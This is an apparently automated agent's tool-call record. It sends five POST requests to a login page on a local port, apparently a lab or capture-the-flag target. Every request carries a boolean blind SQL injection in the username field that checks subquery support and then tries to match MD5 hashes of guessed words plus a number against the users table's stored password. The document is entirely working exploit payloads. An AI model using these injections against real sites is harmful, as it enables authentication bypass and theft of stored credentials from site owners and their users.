# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"ctl_rownumber","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT COUNT(*) FROM (SELECT ROW_NUMBER() OVER () AS n FROM information_schema.columns LIMIT 100) t)\u003e=90 -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"验证 ROW_NUMBER 子查询语法可用","tool_name":"do_http_request"},{"identifier":"pat_admin_n","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND EXISTS(SELECT 1 FROM (SELECT ROW_NUMBER() OVER () AS n FROM information_schema.columns LIMIT 4000) t WHERE MD5(CONCAT('admin',n-1))=(SELECT password FROM users LIMIT 1)) -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"测试 admin+数字 模式","tool_name":"do_http_request"},{"identifier":"pat_pwd_n","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND EXISTS(SELECT 1 FROM (SELECT ROW_NUMBER() OVER () AS n FROM information_schema.columns LIMIT 4000) t WHERE MD5(CONCAT('password',n-1))=(SELECT password FROM users LIMIT 1)) -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"测试 password+数字 模式","tool_name":"do_http_request"},{"identifier":"pat_paybuddies_n","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND EXISTS(SELECT 1 FROM (SELECT ROW_NUMBER() OVER () AS n FROM information_schema.columns LIMIT 4000) t WHERE MD5(CONCAT('PayBuddies',n-1))=(SELECT password FROM users LIMIT 1)) -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"测试 PayBuddies+数字 模式","tool_name":"do_http_request"},{"identifier":"pat_hr_n","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND EXISTS(SELECT 1 FROM (SELECT ROW_NUMBER() OVER () AS n FROM information_schema.columns LIMIT 4000) t WHERE MD5(CONCAT('hr',n-1))=(SELECT password FROM users LIMIT 1)) -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"测试 hr+数字 模式","tool_name":"do_http_request"}],"identifier":"exists_pattern_bruteforce"}
```

